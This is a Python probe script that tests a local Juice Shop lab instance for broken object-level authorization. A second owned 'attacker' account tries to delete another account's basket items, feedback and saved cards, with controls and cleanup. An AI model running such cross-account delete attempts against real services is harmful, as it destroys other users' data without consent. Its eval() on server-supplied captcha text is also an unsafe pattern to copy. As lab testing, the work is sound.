#!/usr/bin/env python3
"""Live delete-surface probe vs local Juice Shop (loopback only).

Owned fresh accounts only. For each surface: owner creates a canary
object, attacker (second owned account) tries DELETE, owner re-reads
state. Second clean run with a fresh object. Cleanup: owner deletes
whatever survives. Tokens/passwords never printed.
"""
import json, secrets, sys, urllib.request, urllib.error

BASE = "http://127.0.0.1:3000"

def req(method, path, token=None, body=None):
    r = urllib.request.Request(BASE + path, method=method)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, data=data, timeout=10) as resp:
            raw = resp.read().decode("utf-8", "replace")
            return resp.status, raw
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def j(raw):
    try: return json.loads(raw)
    except Exception: return {}

def register_login(tag):
    email = f"b0la-{tag}-{secrets.token_hex(4)}@lab.local"
    pw = "Lab!" + secrets.token_hex(8)
    s, raw = req("POST", "/api/Users", body={"email": email, "password": pw, "passwordRepeat": pw})
    assert s in (200, 201), (tag, s, raw[:200])
    s, raw = req("POST", "/rest/user/login", body={"email": email, "password": pw})
    auth = j(raw).get("authentication", {})
    tok = auth.get("token"); login_bid = auth.get("bid")
    assert tok, (tag, s, raw[:200])
    import base64
    payload = tok.split(".")[1]
    payload += "=" * (-len(payload) % 4)
    claims = json.loads(base64.urlsafe_b64decode(payload))
    uid = claims.get("data", {}).get("id")
    bid = login_bid
    return tok, uid, bid

def basket_id(owner):
    return owner[2]

def trial_basketitem(owner, attacker, n):
    marker_qty = 1
    bid = basket_id(owner)
    s, raw = req("POST", "/api/BasketItems", owner[0],
                 {"ProductId": 1, "BasketId": bid, "quantity": marker_qty})
    item = j(raw).get("data", {})
    iid = item.get("id")
    print(f"basketitem run{n}: create status={s} id={iid} basket={bid}")
    if not iid: return "INCONCLUSIVE-create"
    s, raw = req("GET", f"/rest/basket/{owner[2]}", owner[0])
    present_before = str(iid) in raw
    s_del, raw_del = req("DELETE", f"/api/BasketItems/{iid}", attacker[0])
    s, raw = req("GET", f"/rest/basket/{owner[2]}", owner[0])
    items = (j(raw).get("data") or {}).get("Products", [])
    present_after = any(str(p.get("BasketItem", {}).get("id")) == str(iid) for p in items)
    print(f"basketitem run{n}: present_before={present_before} attacker_delete={s_del} present_after={present_after}")
    if present_after:
        req("DELETE", f"/api/BasketItems/{iid}", owner[0])  # cleanup
    return "CONFIRMED" if present_before and not present_after else ("INCONCLUSIVE-nopresent" if not present_before else "NOT_CONFIRMED")

def trial_feedback(owner, attacker, n):
    marker = "b0la-canary-" + secrets.token_hex(6)
    # captcha: fetch then solve arithmetic
    s, raw = req("GET", "/rest/captcha", owner[0])
    cap = j(raw)
    ans = None
    try: ans = str(eval(cap.get("captcha", ""), {"__builtins__": {}}, {}))
    except Exception: pass
    body = {"comment": marker, "rating": 5, "UserId": owner[1]}
    if ans is not None:
        body["captchaId"] = cap.get("captchaId"); body["captcha"] = ans
    s, raw = req("POST", "/api/Feedbacks", owner[0], body)
    fid = j(raw).get("data", {}).get("id")
    print(f"feedback run{n}: create status={s} id={fid}")
    if not fid:
        print("feedback create body:", raw[:300]); return "INCONCLUSIVE-create"
    s, raw = req("GET", f"/api/Feedbacks/{fid}", owner[0])
    present_before = marker in raw
    s_del, raw_del = req("DELETE", f"/api/Feedbacks/{fid}", attacker[0])
    s, raw = req("GET", f"/api/Feedbacks/{fid}", owner[0])
    present_after = marker in raw
    print(f"feedback run{n}: present_before={present_before} attacker_delete={s_del} owner_reread={s} present_after={present_after}")
    if present_after:
        req("DELETE", f"/api/Feedbacks/{fid}", owner[0])
    return "CONFIRMED" if present_before and not present_after else ("INCONCLUSIVE-nopresent" if not present_before else "NOT_CONFIRMED")

def trial_card(owner, attacker, n):
    body = {"fullName": "B0la Canary " + secrets.token_hex(3),
            "cardNum": 4111111111111111, "expMonth": 12, "expYear": 2085}
    s, raw = req("POST", "/api/Cards", owner[0], body)
    cid = j(raw).get("data", {}).get("id")
    print(f"card run{n}: create status={s} id={cid}")
    if not cid:
        print("card create body:", raw[:300]); return "INCONCLUSIVE-create"
    s_del, _ = req("DELETE", f"/api/Cards/{cid}", attacker[0])
    s, raw = req("GET", "/api/Cards", owner[0])
    present_after = any(str(c.get("id")) == str(cid) for c in j(raw).get("data", []))
    print(f"card run{n}: attacker_delete={s_del} present_after={present_after}")
    if present_after:
        req("DELETE", f"/api/Cards/{cid}", owner[0])
    return "CONFIRMED" if not present_after else "NOT_CONFIRMED"

def main():
    owner = register_login("owner")
    attacker = register_login("attacker")
    print(f"accounts ready owner_id={owner[1]} attacker_id={attacker[1]}")
    # Controls: owner deletes own feedback; unauthenticated delete; nonexistent id.
    marker = "b0la-control-" + secrets.token_hex(6)
    s, raw = req("GET", "/rest/captcha", owner[0]); cap = j(raw)
    ans = str(eval(cap.get("captcha", ""), {"__builtins__": {}}, {}))
    s, raw = req("POST", "/api/Feedbacks", owner[0],
                 {"comment": marker, "rating": 5, "UserId": owner[1],
                  "captchaId": cap.get("captchaId"), "captcha": ans})
    fid = j(raw).get("data", {}).get("id")
    s_unauth, _ = req("DELETE", f"/api/Feedbacks/{fid}")
    s, raw = req("GET", f"/api/Feedbacks/{fid}", owner[0])
    print(f"control feedback id={fid} unauth_delete={s_unauth} present_after_unauth={marker in raw}")
    s_own, _ = req("DELETE", f"/api/Feedbacks/{fid}", owner[0])
    s, raw = req("GET", f"/api/Feedbacks/{fid}", owner[0])
    print(f"control owner_delete={s_own} present_after_owner={marker in raw} reread={s}")
    s_none, _ = req("DELETE", "/api/Feedbacks/99999999", attacker[0])
    print(f"control attacker_delete_nonexistent={s_none}")
    for name, fn in [("basketitem", trial_basketitem), ("feedback", trial_feedback), ("card", trial_card)]:
        results = [fn(owner, attacker, n) for n in (1, 2)]
        print(f"RESULT {name}: {results}")

if __name__ == "__main__":
    main()
